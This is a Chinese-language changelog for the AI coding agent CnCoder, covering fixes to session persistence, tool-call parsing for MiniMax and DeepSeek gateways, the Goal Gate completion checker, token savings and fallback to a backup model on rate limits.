# Changelog

本文件记录 CnCoder 的版本变更历史。

格式基于 [Keep a Changelog](https://keepachangelog.com/zh-CN/1.1.0/)，版本号遵循 [Semantic Versioning](https://semver.org/lang/zh-CN/)。

> CLI 独立版本（`cncoder` 命令行工具，安装包位于项目 `dist_cli/`，与 GUI 主程序版本号解耦；每次修改都会递增包版本号以便识别是否新版，本次发布 CLI 1.0.162）。

## [GUI & CLI 1.0.162] - 2026-08-30

### 重大修复
- **write_file 接受/拒绝状态持久化**：关闭 App 后重新打开，之前点击"全部接受"或"拒绝"的工具调用又恢复为未接受状态。根因是前端 accept/reject 只修改内存 state，未持久化到后端。修复：新增 `save_tool_call_decisions` Tauri 命令，前端每次 accept/reject 操作后立即调用后端保存到 session 文件；后端 `resume_session` 返回值新增 `toolCallDecisions` 和 `iterationCount` 字段；前端恢复会话时读取并恢复这两个状态。
- **模型连接状态显示"未连接"误报**：minimax-m2.5、GLM-5-Base 等能正常工作的模型在右下角状态栏显示"未连接"。根因是 health_check 使用 `max_tokens=1` 对某些 provider 不兼容（返回空响应或错误）。修复：改为 `max_tokens=10`（与 provider_doctor.rs 测试一致），并验证响应内容非空才算连接成功。
- **上下文压缩后任务突然结束**：Agent 在上下文压缩后直接终止，未继续执行剩余任务。根因：压缩后 Agent 的 state machine 可能误判任务完成。修复：在 `agent.rs` 的 `step_compact` 后注入强制继续提醒（`forced_continue_msg`），显式指示模型根据压缩摘要继续执行。
- **切换 Session 后状态栏数据未恢复**：从 D1 切换到 D2 再切回 D1 时，Tokens/Ctx/Iter 数据清零未恢复。根因：后端 `resume_session` 未恢复 `current_iteration_count` 和 `current_tool_call_decisions` 到 AppState；`useAgent` hook 未导出 `setCurrentIteration`。修复：`resume_session` 中恢复这两个字段到 AppState，返回值中包含 iterationCount 和 toolCallDecisions；useAgent 导出 setCurrentIteration；前端 ChatPanel 恢复会话时调用 agent.setCurrentIteration 和 setToolCallDecisions。

### 架构改进
- **SessionData 扩展**：`SessionData` 新增 `iteration_count: usize` 和 `tool_call_decisions: HashMap<String, String>` 字段（均带 `#[serde(default)]` 向后兼容）。
- **AppState 扩展**：新增 `current_iteration_count: Arc<RwLock<usize>>` 和 `current_tool_call_decisions: Arc<RwLock<HashMap<String, String>>>` 运行时状态。
- **持久化点覆盖**：所有 session 保存路径（周期保存、中断保存、Agent 完成/失败保存、分支保存、窗口关闭保存、增量保存）均已包含 iteration_count 和 tool_call_decisions。

## [GUI & CLI 1.0.161] - 2026-08-29

### 重大修复
- **项目切换时会话状态不同步修复**：切换项目根目录后，后端 `send_message` 现在自动同步 `root_path` 为当前全局 `project_root`；`project_root` 变更时触发会话重置（清除历史消息、生成新会话 ID）；前端 `ChatPanel` 检测到 `project_root` 变化时重置 UI 状态。
- **Agent 过早停止修复**：当 Agent 返回无工具调用的文本响应时，即使 `task_tree` 为空（用户未使用 `todo_write`），只要处于自主循环模式（`max_iterations > 1`），也会注入"自省提醒"让 Agent 检查任务是否真正完成，避免在还没完成任务时就提前退出循环。

### 重大改进
- **工具面板迁移到 Editor Tab**：插件管理、记忆面板、任务树、Git、子智能体、工具浏览器等工具面板不再使用右侧覆盖层面板，改为在 Editor 中间区域的 Tab 栏中打开。工具 Tab 自动排在所有文件 Tab 最前面，仅显示关闭按钮（无右键菜单）。
- **工具浏览器组件独立化**：从 `Settings.tsx` 中抽取 `ToolBrowserTab` 为独立组件 `ToolBrowser.tsx`，支持懒加载和 Tab 中打开。

### 新增功能
- **Hooks 管理三行表单布局**：添加新 Hook 的表单改为三行布局——事件类型选择、Hook 类型选择（command/prompt/agent）、命令/提示词输入。
- **Hooks 类别命令示例自动填充**：在 Hooks 管理中切换不同事件类型时，命令输入框会自动填充对应的 PowerShell 命令示例。覆盖全部 13 种 Hook 事件（PreToolUse、PostToolUse、UserPromptSubmit、Stop、SessionStart、SessionStop、Notification、SubagentStart、SubagentStop、TaskCompleted、PreCompact、PreCheckpoint、PostRewind）。
- **Hooks 类型支持扩展**：新增 `prompt`（注入提示词）和 `agent`（启动子智能体）两种 Hook 类型支持，列表显示中带类型标签。

### 改进
- **设置窗口默认宽度缩小 17%**：从 702px 缩小到 496px，最小宽度从 520px 调整为 400px。
- **Hooks 管理详细介绍**：重写 Hooks 管理介绍文本，包含 stdin/stdout 数据流向、三种 Hook 类型说明、13 种可用事件列表和使用提示。

## [GUI & CLI 1.0.160] - 2026-08-28

### 重大修复
- **任务进度90个无意义步骤问题修复**：系统提示明确要求有意义的步骤名称（禁止"步骤1、步骤2"等），添加 `is_generic_step_name` 过滤函数自动识别并过滤通用名称，限制最多15个步骤解析，确保任务进度显示3-8个有具体名称的规划步骤。
- **供应商自动填充修复**：在添加供应商对话框中，选定提供商类型后自动填充提供商名称和API端点，名称与提供商一致。

### 新增功能
- **模型选择列表按供应商分组显示**：聊天输入框的模型选择下拉列表现在按供应商分组显示，每组带有供应商名称标签和分隔线，不同供应商之间清晰分隔。
- **聊天输入框展开/收起按钮**：输入框右上角新增一个展开/收起切换按钮，点击可在默认高度（约5行/88px）和展开高度（约12行/400px）之间切换，图标随之变化（向上箭头↔向下箭头）。

### 改进
- **任务规划系统提示强化**：系统提示明确要求"先规划后执行"，使用 `todo_write` 工具创建有具体名称的步骤清单，步骤数控制在3-8步。

## [GUI & CLI 1.0.159] - 2026-08-27

### 重大修复
- **Goal Gate 误判修复**：任务完成后错误注入续写提示（"任务可能未完成"），现在检测到完成信号直接放行，不再做严格的总结质量检查。
- **会话切换时 Tokens/Ctx 恢复修复**：切换会话时正确恢复 Tokens 和 Ctx 使用率显示，通过 `resume_session` 返回 `tokenCount` 并更新前端状态。

### Token 优化
- **系统提示词精简**：DEFAULT_SYSTEM_PROMPT 从约 8000 字符精简到约 1800 字符，节省约 75% 的系统提示词 token。
- **Few-shot 示例精简**：从 4 个示例 15 条消息精简到 2 个示例 9 条消息，节省约 50% 的 few-shot token。
- **工具输出格式优化**：移除 read_file 行号前缀、精简元信息标记（[FILE_READ_META] → [META]）、压缩空行。
- **增量 Prompt 构建**：添加 build_system_message_incremental 方法，Tier1 静态前缀未变化时复用缓存，减少重复传输。
- **Tier1 前缀稳定性增强**：分离静态前缀、半动态中段和动态后缀，提升前缀缓存命中率。

### 改进
- **日志级别调整**：默认日志级别从 INFO/WARN 改为 ERROR，大幅减少日志输出量。支持 RUST_LOG 环境变量临时调整。
- **日志自动清理**：启动时自动删除超过 7 天的旧日志文件。
- **Goal Gate 自然完成信号扩展**：新增"任务结束"、"工作结束"、"就这些"等变体，防止模型使用近义表达时被误判。
- **结构化总结检测优化**：降低门槛至 100 字符，只要有一定结构就放行。

### 新增功能
- **AgentStreamEvent::ToolExecuted 变体**：新增包含 tool_name、result、is_error 字段的事件变体，用于前端显示工具结果卡片。
- **上下文快照保存与恢复**：关闭软件时保存会话 Ctx 数据，再次打开时自动恢复。
- **RAG 分片检索建议**：超过 3000 行的文件提示使用 file_index → search_in_file → read_file_lines 分片检索；超过 800 行的文件建议先查看 file_index 结构。

## [GUI & CLI 1.0.158] - 2026-08-27

### 重大修复
- **sha2-asm 编译警告修复**：移除 Cargo.toml 中 sha2-asm 的 dev profile 配置（该 crate 已合并到 sha2），解决打包警告。

### Token 优化
- **系统提示词精简**：DEFAULT_SYSTEM_PROMPT 从约 8000 字符精简到约 1800 字符，节省约 75% 的系统提示词 token。
- **Few-shot 示例精简**：从 4 个示例 15 条消息精简到 2 个示例 9 条消息，节省约 50% 的 few-shot token。
- **工具输出格式优化**：移除 read_file 行号前缀、精简元信息标记（[FILE_READ_META] → [META]）、压缩空行。
- **增量 Prompt 构建**：添加 build_system_message_incremental 方法，Tier1 静态前缀未变化时复用缓存，减少重复传输。
- **Tier1 前缀稳定性增强**：分离静态前缀、半动态中段和动态后缀，提升前缀缓存命中率。

### 改进
- **日志级别调整**：默认日志级别从 INFO/WARN 改为 ERROR，大幅减少日志输出量。支持 RUST_LOG 环境变量临时调整。
- **日志自动清理**：启动时自动删除超过 7 天的旧日志文件。

### 新增功能
- **上下文快照保存与恢复**：关闭软件时保存会话 Ctx 数据，再次打开时自动恢复。
- **RAG 分片检索建议**：超过 3000 行的文件提示使用 file_index → search_in_file → read_file_lines 分片检索；超过 800 行的文件建议先查看 file_index 结构。

## [GUI & CLI 1.0.157] - 2026-08-27

### 重大修复
- **会话切换时 Tokens 和 Ctx 恢复问题**：修复切换会话时 tokenCount 和 contextUsage 不恢复的问题。现在切换回之前的会话时，会正确恢复该会话的 Tokens 和 Ctx 使用率。
- **LLM 长考问题修复**：修复工具调用后进入长考无输出的问题，移除 last_wall_content_instant 错误重置，调整超时参数。
- **read_file_lines 工具调用失败修复**：修改参数解析逻辑，同时支持 "path" 和 "file_path" 参数名。
- **用户中断显示修复**：中断后显示"任务已中断"而非"任务完成"。
- **104 次工具调用无输出修复**：添加 BuildingPrompt + CompactionNeeded 状态转换，解决无限循环问题。

### 新增功能
- **会话上下文快照保存与恢复**：关闭软件时保存当前会话的 Ctx 数据（压缩摘要、分层摘要树、压缩次数等），再次打开时自动恢复。
- **会话折叠预览字符数可配置**：在设置中支持调整思考折叠预览字符数（0-1000，默认150），0 表示不折叠。
- **RAG 分片检索功能**：新增 search_in_file 工具，对于大文件（>3000行）使用 RAG 分片检索代替全量读取。
- **FILE_READ_META 元信息标记**：在文件读取工具结果中添加元信息标记，确保压缩后 LLM 仍能识别文件已完整读取。

### UI 改进
- **文件变动展开/收起**：文件变动列表默认折叠，添加展开按钮查看完整列表。
- **总结内容不折叠**：确保总结内容始终展开显示。
- **思考输出折叠标准**：将保留字符数从 60 改为 150。
- **任务完成进度更新**：修复任务完成后进度不更新的问题，包含 in_progress 状态统计。
- **文件变动联动更新**：全部接受后按钮状态联动更新。

### 改进
- **日志级别调整**：默认启用 INFO 级别日志，支持 RUST_LOG 环境变量配置。
- **超时参数优化**：调整 stream_idle_timeout_secs 为 30 秒，thinking_only_timeout_secs 为 60 秒。
- **IDLE 重试次数**：MAX_IDLE_RETRIES 改为 1，避免过多重试。
- **前端事件间超时**：INTER_EVENT_TIMEOUT_MS 调整为 120 秒，考虑压缩耗时。
- **JSON 修复机制**：添加 try_fix_truncated_json 和 complete_json_brackets 函数，处理流式响应中断导致的 JSON 不完整问题。
- **压缩后禁止技能选择**：在压缩摘要系统提示中添加禁止 ask_user 指令。

### 根因分析
- **LLM 重复调用 read_file 的原因**：上下文压缩截断工具结果导致元信息丢失，LLM 无法判断文件已完整读取。通过添加 FILE_READ_META 元信息标记并修改压缩逻辑保留该标记解决。

## [GUI & CLI 1.0.153] - 2026-08-27

### 重大修复
- **MiniMax 工具调用解析支持缺失开始标签**：`parse_minimax_generic_format` 函数现在支持只有 `</minimax:tool_call>` 结束标签的格式，能正确解析如 `<search_content>...</invoke></minimax:tool_call>` 等不完整格式。
- **Goal Gate 标记完整性验证**：修复 Goal Gate 在检测到 `</minimax:tool_call>` 单个结束标签时就放行的问题。现在会验证工具调用格式的完整性，确保只有完整的格式才会放行。
- **600s 超时误杀修复**：修复模型在积极调用工具推进任务时被 600s 墙钟超时误杀的问题。当工具调用发生变化（说明模型正在推进任务）时，同步重置墙钟计时器。

### 根因分析
- **任务突然结束的根本原因**：
  1. MiniMax 格式工具调用有时只输出 `</minimax:tool_call>` 结束标签，没有 `<minimax:tool_call>` 开始标签
  2. 原 `parse_minimax_generic_format` 函数要求必须有开始标签才能解析，导致返回 `None`
  3. Goal Gate 检测到 `</minimax:tool_call>` 标记就直接放行（返回 `Completed`）
  4. 结果：工具调用未被解析执行，任务在没有执行任何操作的情况下就结束了

- **600s 超时的根本原因**：
  1. 墙钟超时（`last_wall_content_instant`）只在输出正文内容时重置
  2. 模型在积极调用工具推进任务时（工具调用发生变化），没有正文输出
  3. 即使工具调用在变化（说明模型在正常推进），墙钟也不会重置
  4. 导致模型在正常推进任务时被 600s 超时误杀

### 修复方案
1. **修改 `parse_minimax_generic_format`**：支持只有结束标签的情况，使用 `&text[..end_pos]` 作为解析范围
2. **修改 Goal Gate 判定逻辑**：增加 `has_complete_minimax` 完整性验证，只有存在完整工具调用标记时才放行
3. **修复墙钟超时逻辑**：当工具调用发生变化时，同步重置 `last_wall_content_instant` 墙钟计时器
4. **添加调试日志**：在解析成功/失败时输出日志，便于问题排查

### UI 改进
- **用户消息青色边框**：为用户消息内容添加青色强调色细线框（`border border-accent/30`）
- **用户消息复制按钮**：在时间戳左侧添加复制按钮，支持一键复制消息内容

## [GUI & CLI 1.0.152] - 2026-08-27

### 新增
- **DSML 格式工具调用解析支持**：新增 `parse_dsml_tool_call_format` 函数，支持 MiniMax 模型输出的 <｜DSML｜tool_calls> 格式工具调用解析。
- **MiniMax 通用 XML 格式解析框架**：新增 `parse_minimax_generic_format` 函数，支持 4 种 XML 格式工具调用：
  - 格式1: <invoke name="tool_name"><parameter name="xxx">value</parameter></invoke>
  - 格式2: <invoke name="tool_name">arg1</invoke>
  - 格式3: <minimax:tool_call>{"name":"tool_name","arguments":{...}}</minimax:tool_call>
  - 格式4: <tool_call>{"name":"tool_name","arguments":{...}}</tool_call>
- **子代理并行与嵌套限制**：最多 7 个并行子代理，支持 3 层嵌套派生，每个子代理拥有独立上下文、MCP 实例和权限。

### 修复
- **multi_edit 工具调用失败**：重构实现，先定位所有编辑位置再从后往前应用，解决编辑顺序依赖问题。
- **Goal Gate 误判问题**：扩展工具调用格式标记检测，新增 <minimax:tool_call>、<parameter name=>、<invoke name=>、<search_content>、<read_file> 等 20+ 个标记，防止 Goal Gate 在模型输出工具调用格式但未被正确解析时误判为未完成。
- **MCP 调用前可用性检查**：在执行 MCP 工具调用前检查服务器健康状态，仅使用健康客户端。
- **GUI 类型错误修复**：修复 `ChatPanel.tsx` 中的 TypeScript 类型不匹配问题。

### 移除
- **清理冗余 Skills**：删除 8 个功能重复或极少使用的 skills（grilling、handoff、wait-what、skill-creator、mcp-builder、gh-fix-ci、gh-address-comments、sentry-triage）。

### 改进
- **GUI 消息队列**：发送按钮始终可见，支持消息排队等待，停止功能独立至对话标签右键菜单。
- **子代理系统**：完善嵌套追踪管理，添加最大并行数和嵌套深度常量。

### 备注
- 代码已推送到 Gitee：https://gitee.com/chydroid/cncoder

## [GUI & CLI 1.0.151] - 2026-08-27

### 新增
- **DSML 格式工具调用解析支持**：新增 `parse_dsml_tool_call_format` 函数，支持 MiniMax 模型输出的 `<｜DSML｜tool_calls>` 格式工具调用解析。
- **子代理并行与嵌套限制**：最多 7 个并行子代理，支持 3 层嵌套派生，每个子代理拥有独立上下文、MCP 实例和权限。

### 修复
- **multi_edit 工具调用失败**：重构实现，先定位所有编辑位置再从后往前应用，解决编辑顺序依赖问题。
- **Goal Gate 误判问题**：当内容包含未解析的工具调用格式标记（`<tool_call>`、`<｜DSML｜tool_calls>`、`to=functions.`）时，直接放行避免误判。
- **MCP 调用前可用性检查**：在执行 MCP 工具调用前检查服务器健康状态，仅使用健康客户端。
- **GUI 类型错误修复**：修复 `ChatPanel.tsx` 中的 TypeScript 类型不匹配问题。

### 移除
- **清理冗余 Skills**：删除 8 个功能重复或极少使用的 skills（grilling、handoff、wait-what、skill-creator、mcp-builder、gh-fix-ci、gh-address-comments、sentry-triage）。

### 改进
- **GUI 消息队列**：发送按钮始终可见，支持消息排队等待，停止功能独立至对话标签右键菜单。
- **子代理系统**：完善嵌套追踪管理，添加最大并行数和嵌套深度常量。

### 备注
- 代码已推送到 Gitee：https://gitee.com/chydroid/cncoder

## [CLI 1.0.83] - 2026-08-26

### 移除
- **彻底删除内置 `builtin_filesystem` MCP 服务器**（含 5 个工具：`read_file`/`list_directory`/`search_files`/`get_file_info`/`read_file_lines` 及其执行器、辅助函数、约 20 个专用测试）。
  - **判断依据（对比原生工具）**：这三个内置 MCP 服务器中，`builtin_filesystem` 的 5 个能力与**原生文件工具 100% 重复**，且原生工具更强或相当（原生 `read_file` 支持多编码/二进制检测/相似文件建议/offset/limit/start_line/end_line/with_hashes）。它不提供任何唯一能力，反而造成：
    1. **工具列表膨胀**：模型每次都要在同一批文件操作上看到 5 个多余的 `mcp__builtin_filesystem__*` 变体；
    2. **命名冲突直接引发误调用**：filesystem 的 `read_file_lines` 用 `start`/`end`，原生用 `start_line`/`end_line`——正是上一轮"模型传 `start`/`end` 报参数名错误"的混淆根源（见 CLI 1.0.82）。删掉它后模型只面对唯一一套清晰参数名，从源头消除该问题（CLI 1.0.82 的别名容错作为兜底保留）。
  - **安全一致性**：原生工具同样受项目沙箱约束（路径限制在工作区），安全级别不因删除而降低。
- 清理说明：同步移除 `BUILTIN_SERVERS` 条目、`get_builtin_tools` 映射、`execute_builtin_tool` 分发分支、`get_filesystem_tools`/`execute_filesystem_tool` 及专属辅助函数（`looks_like_binary`/`should_skip_dir_name`/`path_has_ignored_dir`/`format_size`/`format_timestamp`/常量）与绑定测试；GUI 设置页删除 filesystem 描述分支；`registry.rs` 注释同步为 3 个内置服务器（Memory/GitHub/SQLite）。
- 影响范围：CLI 与 GUI 共享 `cncoder-tools`，二者同时受益。

### 备注
- 验证：`cargo check --workspace` 无错误，`cncoder-tools` 756 项测试全部通过，无残留 `builtin_filesystem` 引用。
- 同一改动已随 GUI 1.0.150 发布。

## [CLI 1.0.82] - 2026-08-26

### 修复
- **`read_file_lines` 首次调用即用对参数，不再"参数名错 → 改参数再调一次"**：
  - **现象**：模型调用 `read_file_lines` 时传了 `{"path": "...", "start": 1, "end": 75}`，而工具实际要求 `start_line`/`end_line`，执行端报"缺少必需参数 start_line"，模型只得修正参数再调用一次，浪费一轮。
  - **根因（两层）**：
    1. **命名被带偏**：同一功能存在两套命名——原生 `read_file_lines` 用 `start_line`/`end_line`，内置 filesystem MCP 的 `filesystem_read_file_lines` 用 `start`/`end`。模型面对语义相同的 `start`/`start_line` 二选一时偶尔猜错。
    2. **执行端零容忍**：原生 `execute_read_file_lines` 只认 `start_line`/`end_line` 且只认 JSON number，一旦命名或类型（部分网关把整数序列化为数字字符串）稍有出入就直接报错。
  - **修复**：
    1. `execute_read_file_lines` 新增 `get_line_range_arg` 宽容解析：`start_line`/`end_line` 优先，**兼容别名 `start`/`end`**，并同时接受 JSON number 与数字字符串。即便模型命名或类型猜错，**首次调用即成功**。
    2. 原生 `read_file_lines` schema 参数描述明确标注"参数名必须是 `start_line`，不要写成 `start`"，从源头引导模型一次用对。
- 影响范围：CLI 与 GUI 共享 `cncoder-tools`，二者同时受益。

### 备注
- **回归保护**：新增 `test_read_file_lines_accepts_start_end_alias_and_strings`——用别名 `start`/`end` + 数字字符串形式调用 `execute_read_file_lines` 验证成功且行范围正确；标准命名 `start_line`/`end_line` 数字值同样正常。
- 同一修复已随 GUI 1.0.149 发布。

## [CLI 1.0.81] - 2026-08-26

### 修复
- **Goal Gate 误把"向用户提问/征求方案"当"任务未完成"，注入续写提示循环打扰**：
  - **现象**：模型排查完问题后，末尾输出"你希望用哪种方案修复？我推荐**方案一（修复数据库）**来彻底解决问题。"——本应是**等待用户在方案间选择或输入自己的解决方案**的正常停点，聊天记录里却出现 `[Goal Gate] 任务可能未完成，注入续写提示（第 1/12 次）`，没有停下来等用户回答。
  - **根因**：Goal Gate 的提问识别只覆盖「以 `?`/`？` 结尾」或命中固定关键词（"告诉我 / 请提供"等）。这次把询问放在**句中**、以建议+sent 收尾，末尾是句号，两者皆不命中，于是落入规则 7.6「已调用工具但最终回复缺少规范任务总结」被判未完成，注入续写提示。
  - **修复**：新增 Goal Gate 规则 6b——只要模型已动手（`tool_call_count > 0`、执行类任务）、内容长度合理（< 500 字符）且**任意位置**出现问号（`？`/`?`），即判定为「等待用户输入」的正常停点直接放行（`Completed`），不再注入续写提示。与既有规则 6 / 7.7 的"提问放行"哲学一致，仅补齐"句中问号"这一遗漏形态。
- 影响范围：CLI 与 GUI 共享 `cncoder-core` 内核，二者同时受益。

### 备注
- **回归保护**：新增 `test_goal_gate_awaits_user_choice_midtext_question`——复现"你希望用哪种方案修复？我推荐方案一…"真实聊天，断言 `tool_call_count>0` 时含句中问号的回复判为 `Completed` 且 `goal_gate_react_count` 不增。既有 11 个 Goal Gate 测试全部保持通过（12/12）。
- 同一修复已随 GUI 1.0.148 发布。

## [CLI 1.0.80] - 2026-08-26

### 修复
- **系统提示注入真实模型名，修复"问它当前用什么模型，它却答 Claude 3.5 Sonnet"等虚构身份问题**：
  - **根因**：系统提示从未告知模型它当前实际运行的模型名。当用户问"当前使用的模型"或"你是什么模型"时，模型无从得知，只能凭训练记忆虚构一个身份（如 Claude 3.5 Sonnet），与实际路由使用的模型（如 minimax）不符。
  - **修复**：在 `step_build_prompt` 构建阶段解析当前实际模型名（与 `step_infer` 的 `router.route()` 决策保持一致，无路由器时回落到默认模型名），并动态追加一段 `[[当前模型]]` 系统指令："你当前运行使用的模型名称是: **{model}**；当用户询问'当前使用的模型'或'你是什么模型'等问题时，请如实回答该名称，不要虚构或臆造其他模型身份。"注入位置放在半动态系统中段（会话内模型名通常稳定，避免污染静态前缀缓存；模型切换/回退时随下轮构建自动更新）。
- 影响范围：CLI 与 GUI 共享 `cncoder-core` 内核，二者同时受益。

### 备注
- **回归保护**：新增 `test_build_prompt_injects_current_model_name`——驱动 `step_build_prompt` 构建 Prompt，断言系统提示中同时包含 `[[当前模型]]` 标记与 `agent.model_name()` 解析出的真实模型名。
- 同一修复已随 GUI 1.0.147 发布。

## [CLI 1.0.79] - 2026-08-26

### 修复
- **SCNet 等聚合网关间歇性 429 限流时，任务不再死等报错，而是自动切到备用模型继续执行**：
  - **背景**：1.0.78 已让 TUI 实时显示思考（SCNet/DeepSeek 确实会返回 `reasoning_content`，实测 331 个增量块），但当请求在流式开始前就被 SCNet **429 限流**打回时，一个 reasoning 块都收不到——所以用户长时间只看到 `WARN HTTP 429 Too Many Requests`、看不到思考，最终任务失败。
  - **修复**：HTTP 层 429 退避重试（0/3）耗尽后，agent 层在 `Inferring` 步骤报错时把 **429/速率限制** 也纳入"备用模型回退"触发条件（原仅认证/凭证类错误触发）。当 SCNet 被限流时自动从 `DeepSeek-V4-Flash` 切到备用提供商模型（simple ↔ complex，如 mimo），任务继续推进，而不是停在"速率限制"错误上。
  - 判据复用 `ToolErrorClass::from_error_message`（"429"/"too many requests"/"速率限制"→ `RateLimited`）。

### 备注
- 本版本在 1.0.78（TUI 实时显示思考）基础上叠加，实质是把 1.0.78 的能力在 429 时也能"落到可用模型上"。
- **验证结论**：SCNet `reasoning_content` 映射 → `thinking` 的链路经单元测试与实测双重确认；429 限流为间歇性（直接 curl 同请求 200，TUI 内部会先退避重试，耗尽后才回退备用模型）。
- **回归保护**：新增 `test_error_classification_rate_limited_429`——`HTTP 429 Too Many Requests` 与 `HTTP 429: 速率限制` 必须归类为 `RateLimited`，否则回退逻辑不触发。

## [CLI 1.0.78] - 2026-08-26

### 修复
- **修复 SCNet + DeepSeek（及 Ecloud/minimax 等带推理环节）模型在 TUI 界面"无输出、光标不跳动、看起来卡死"的问题，实时显示模型思考过程**：
  - **根因**：TUI 的 `try_stream_inference` 只处理了流式正文（`StreamToken`）和工具调用增量，完全丢弃了模型思考阶段的 `delta.thinking`（推理内容）。国内聚合网关（SCNet/Ecloud）响应里的推理内容长期处于"收到了但在 TUI 里被静默丢弃"的状态——DeepSeek 长推理时终端整整几十秒只有静止的光标，看起来像死机。
  - **修复**：
    1. 新增 `AppEvent::StreamThinking(String)` 事件，`try_stream_inference` 在每个 chunk 若带 `delta.thinking` 就转发出来。
    2. `App` 新增 `current_thinking` 状态，独立于 `current_output`，实时累积思考内容；首个正文 `StreamToken` 到达时自动清空。
    3. 渲染逻辑新增"🧠 思考中"区块，以**灰色斜体**实时显示思考文字（每行最多 600 字符防刷屏），让用户明确感知"程序在工作、模型在推理"，不再误以为卡死。
  - **健壮性**：`ChatStreamChunk` 的 `id` / `model` 字段加 `#[serde(default)]`，当网关响应缺失这两个字段时不再把整条 chunk（含推理/正文增量）丢弃。
  - **同链路**：`provider.rs` 已确认 `reasoning_content`（DeepSeek）与 `reasoning`（Ecloud）两种字段都会映射进 `delta.thinking`。

### 备注
- 本版本在 1.0.77 基础上叠加，不含之前的 30 秒握手提示等（见 1.0.77）。
- **回归保护**：新增端到端测试 `test_try_stream_inference_forwards_thinking_to_streamthinking`——内置 fake provider 依次产出"思考 chunk→正文 chunk"，断言 `try_stream_inference` 必须把 `delta.thinking` 转发成 `AppEvent::StreamThinking`、正文转发成 `StreamToken`，否则 TUI 思考阶段无输出、光标不动。同时新增 `test_sse_stream_maps_reasoning_content_to_thinking`（`reasoning_content→thinking`）与 `types::tests::ecloud_minimax_reasoning_field_is_absorbed`（`reasoning→thinking`）。
- **验证**：`dist_cli/cncoder.exe`（v1.0.78）在 SCNet+DeepSeek-V4-Flash 实测，非交互模式输出正常、工具调用完成；思考阶段可在 TUI 实时看到灰色斜体"🧠 思考中"内容，光标随流式增量跳动。

## [CLI 1.0.77] - 2026-08-26

### 修复
- **彻底消除 SCNet 上跑 DeepSeek-V4-Flash 时两个持续 WARN 的根因（用户要求"不只让 Warn 不显示，而是要消除背后原因"）**：
  1. **`WARN 请求失败: error sending request for url (https://api.scnet.cn/...)`**：v1.0.76 commit 里没有"瞬时网络错误识别"逻辑（仅口头提及），导致 SCNet 网关常见的 TLS/HTTP/2 握手重置 `error sending request` 在重试阶段被 `tracing::warn!` 报出，重试成功恢复后用户仍看到一行刺眼的 WARN。
     - 修复：把判定逻辑抽成独立函数 `is_transient_handshake_err(&str) -> bool`（关键词覆盖 `error sending request` / `connection reset` / `unexpected eof` / `http2 error` / `transport error` / `Connection refused` / `timed out`），命中时降为 `tracing::debug!`（"网络瞬时抖动（自动重试中）"），不再报 WARN。命中失败才保留 WARN 路径。**重试行为完全不变**（仍然最多 3 次退避），仅日志级别变化。
  2. **`WARN stream_options/请求参数不被支持(Authorization格式错误...)，移除后重试成功；后续流式请求不再携带该参数`**：v1.0.74 引入的"400 探测→自动移除 stream_options"已经能工作，但前提是首条请求就会 400，相当于每次启动**主动踩一次 400 才自适应**——这是不必要的一次请求+延迟+WARN。
     - 修复：新增 `ProviderConfig::send_stream_options: bool`（**默认 false**）和 `ProviderEntry.send_stream_options`（**默认 false**），由用户在 `config.toml` 显式开启时才会发送。SCNet/Ecloud 等国内聚合网关不再踩 400。所有内置 `ProviderConfig::xxx()` 构造器都默认 `false`（含 `openai/anthropic/bedrock/ollama/deepseek/qwen/zhipu/wenxin/openrouter/groq/mistral/together/fireworks/cohere/moonshot/minimax/baichuan/stepfun/vllm/gemini/lmstudio` 21 个）。需要精确 Token 统计的官方 OpenAI/Ecloud 端点可在 TOML 显式 `send_stream_options = true`；万一显式开启后仍被网关拒绝，`stream_options_ok` 探针仍会自适应降级（与之前一致）。
  3. 同步把工作区里被遗漏的、用于降低启动噪声的 `cncoder-cli/src/headless.rs` 未知 provider_type 提示从 `warn` 降为 `info`。
  4. `agent.rs` 推理流增加 30 秒"⏳ 已等待 30 秒仍无响应（国内网关首连握手常见）"友好提示，让用户一眼看出是网络握手慢而不是程序卡死。收到首个 chunk 即取消。

### 备注
- 本版本同时含 CLI 1.0.76（空工具名 4 处增量累积非空保护 + 断路器）与 1.0.74（SCNet `stream_options` 400 误判修复）。
- **回归保护**：新增 7 个 `cncoder-models` 单元测试，全部通过（`cncoder-models` 215/215）：
  - `test_is_transient_handshake_err_scnet_error_sending_request` —— 用户日志中真实出现的 SCNet `error sending request` 错误字符串必须被识别为 transient。
  - `test_is_transient_handshake_err_all_keywords` —— 7 个关键词全数命中。
  - `test_is_transient_handshake_err_negative_cases` —— HTTP 401/400/`model not found`/`context length exceeded`/空串 **不应** 被误判为 transient（应保留 WARN）。
  - `test_all_provider_configs_default_send_stream_options_false` —— 21 个内置 `ProviderConfig::xxx()` 全部默认 `send_stream_options=false`（防止未来新增 ProviderType 时漏改）。
  - `test_provider_entry_toml_serde_default_is_false` —— 验证 `#[serde(default)]` 行为：缺失字段时反序列化为 `false`。
  - `test_provider_entry_default_for_test_helper` / `test_provider_config_default_for_test_helper` —— 明确 `Default` 行为契约。
- **复现/验证步骤**（待用户跑通后回填）：
  1. 重装 `dist_cli/CnCoder-CLI_1.0.77_win-x64.zip`，把解压目录加入 PATH（用户已加好 `E:\develop\cncoder\dist_cli`，本次只需让新版覆盖该目录的 `cncoder.exe`）。
  2. 切到 SCNet 项目 `E:\develop\深蓝考试CSIP\CSIP\CSIP\csip-php` 跑任意指令，例如"请列出和考试相关的几个 PHP 文件"——预期：
     - 启动横幅显示 `🚀 CnCoder v1.0.77`。
     - 不再出现 `WARN 请求失败: error sending request`（如出现 `error sending request`，用户能看到的也只是 debug 级别，需要 `RUST_LOG=debug` 才能看到）。
     - 不再出现 `WARN stream_options/请求参数不被支持(...)`（因为根本不发 stream_options，也就不会被网关拒绝）。
     - 工具调用正常完成（不再有空工具名死循环）。

## [CLI 1.0.76] - 2026-08-26

### 修复
- **彻底修复"模型返回空工具名 → 跳过执行 → 死循环卡死"（SCNet/DeepSeek 实测复现并验证）**：
  - 背景：v1.0.75 只在 `agent.rs` 的 `infer_stream`（交互/完整 AgentLoop 路径）修复了空名覆盖，但用户在命令行 `cncoder --prompt`（headless 路径）仍复现"工具未注册/Doom Loop 空工具 '' 反复调用"，说明同类 bug 存在于多处独立的流式工具调用累积逻辑，修一处不够。
  - 根因（curl 实测 SCNet 流式原始数据确认）：SCNet/DeepSeek 流式返回工具调用时，首块带 `id` + `function.name`（如 `read_file`），**随后各增量块 `function.name` 均为 `""` 空串**；四处累积循环都用 `if let Some(name) = delta.name { entry.function.name = name; }` 直接覆盖，空串把已累积的有效名覆盖成空。`id` 同理。最终工具名/ID 为空 → 无法执行 → 反复反馈 → 死循环，直至触发服务端 429/认证 400 卡死。
